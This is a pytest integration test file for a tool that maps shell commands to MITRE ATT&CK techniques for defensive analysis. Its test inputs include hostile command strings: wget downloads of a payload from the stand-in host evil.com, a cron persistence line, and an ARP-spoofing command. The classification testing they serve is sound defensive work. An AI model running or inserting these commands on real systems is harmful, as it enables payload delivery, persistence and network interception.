"""
Integration tests for the full Auto-Mapper pipeline.
"""

import pytest
import json
from mitre_auto_mapper import AutoMapper


class TestIntegration:
    """End-to-end integration tests."""

    @pytest.fixture
    def mapper(self, tmp_path):
        return AutoMapper(
            domain="enterprise",
            mappings_dir="mappings",
            active_learning=True,
            confidence_threshold=0.75,
            feedback_db_path=str(tmp_path / "feedback.json")
        )

    def test_full_pipeline_wget(self, mapper, tmp_path):
        """Test full pipeline with wget command."""
        result = mapper.map_command(
            "wget http://evil.com/payload.sh -O /tmp/payload.sh",
            context={"cwd": "/tmp", "user": "www-data", "hostname": "web-01"}
        )

        assert result["command"] == "wget http://evil.com/payload.sh -O /tmp/payload.sh"
        assert len(result["mappings"]) > 0

        # Generate JSON-LD report
        report = mapper.generate_report(result, format="json-ld")
        assert report["@type"] == "Report"
        assert len(report["attack_patterns"]) > 0

        # Save report
        path = mapper.save_report(report, "test_report", "json")
        assert path.exists()

    def test_full_pipeline_cron(self, mapper):
        """Test full pipeline with cron command."""
        result = mapper.map_command(
            "echo '* * * * * /tmp/payload.sh' | crontab -",
            context={"cwd": "/etc", "user": "root", "hostname": "server-01"}
        )

        tech_ids = [m.technique_id for m in result["mappings"]]
        assert "T1053.003" in tech_ids

        # Check Diamond Model is present
        mapping = result["mappings"][0]
        assert "diamond_model" in mapping.__dict__ or hasattr(mapping, "diamond_model")

    def test_context_aware_mapping(self, mapper):
        """Test that context changes technique mapping (I3TM extension)."""
        # wget in /tmp - should map to T1105
        result_tmp = mapper.map_command(
            "wget http://evil.com/payload.sh",
            context={"cwd": "/tmp", "user": "www-data"}
        )
        tmp_techs = [m.technique_id for m in result_tmp["mappings"]]

        # wget in /etc/cron.d - should map to T1053.003
        result_cron = mapper.map_command(
            "wget http://evil.com/payload.sh -O /etc/cron.d/update",
            context={"cwd": "/etc/cron.d", "user": "root"}
        )
        cron_techs = [m.technique_id for m in result_cron["mappings"]]

        # Different contexts should produce different top mappings
        assert tmp_techs != cron_techs or result_tmp["mappings"][0].technique_id != result_cron["mappings"][0].technique_id

    def test_active_learning_feedback(self, mapper):
        """Test active learning feedback loop."""
        result = mapper.map_command(
            "wget http://evil.com/payload.sh",
            context={"cwd": "/tmp"}
        )

        # Provide feedback
        feedback = mapper.provide_feedback(
            command="wget http://evil.com/payload.sh",
            context={"cwd": "/tmp"},
            predicted_technique=result["mappings"][0].technique_id,
            predicted_confidence=result["mappings"][0].confidence,
            human_correction="T1105",
            analyst_id="test_analyst"
        )

        assert feedback.predicted_technique == result["mappings"][0].technique_id

        # Check feedback summary
        summary = mapper.get_feedback_summary()
        assert summary is not None
        assert summary["total_feedback"] >= 1

    def test_navigator_layer_export(self, mapper):
        """Test ATT&CK Navigator layer export."""
        result = mapper.map_command(
            "wget http://evil.com/payload.sh && chmod +x payload.sh",
            context={"cwd": "/tmp"}
        )

        layer = mapper.generate_report(result, format="navigator")
        assert layer["name"] == "MITRE ATT&CK Auto-Mapper Report"
        assert "techniques" in layer
        assert "gradient" in layer

    def test_synthetic_data_generation(self, mapper):
        """Test synthetic data generation pipeline."""
        scenarios = mapper.generate_synthetic_data(
            technique_id="T1105",
            tactic="Command and Control",
            num_variants=10
        )

        assert len(scenarios) == 10
        for scenario in scenarios:
            assert scenario.technique_id == "T1105"
            assert len(scenario.steps) > 0

    def test_ics_domain_mapping(self, tmp_path):
        """Test ICS-specific technique mapping."""
        ics_mapper = AutoMapper(
            domain="ics",
            mappings_dir="mappings",
            active_learning=False,
            feedback_db_path=str(tmp_path / "ics_feedback.json")
        )

        result = ics_mapper.map_command(
            "arpspoof -i eth0 -t 192.168.100.10 192.168.100.1",
            context={"cwd": "/opt/scada", "user": "operator"}
        )

        tech_ids = [m.technique_id for m in result["mappings"]]
        assert "T0830" in tech_ids
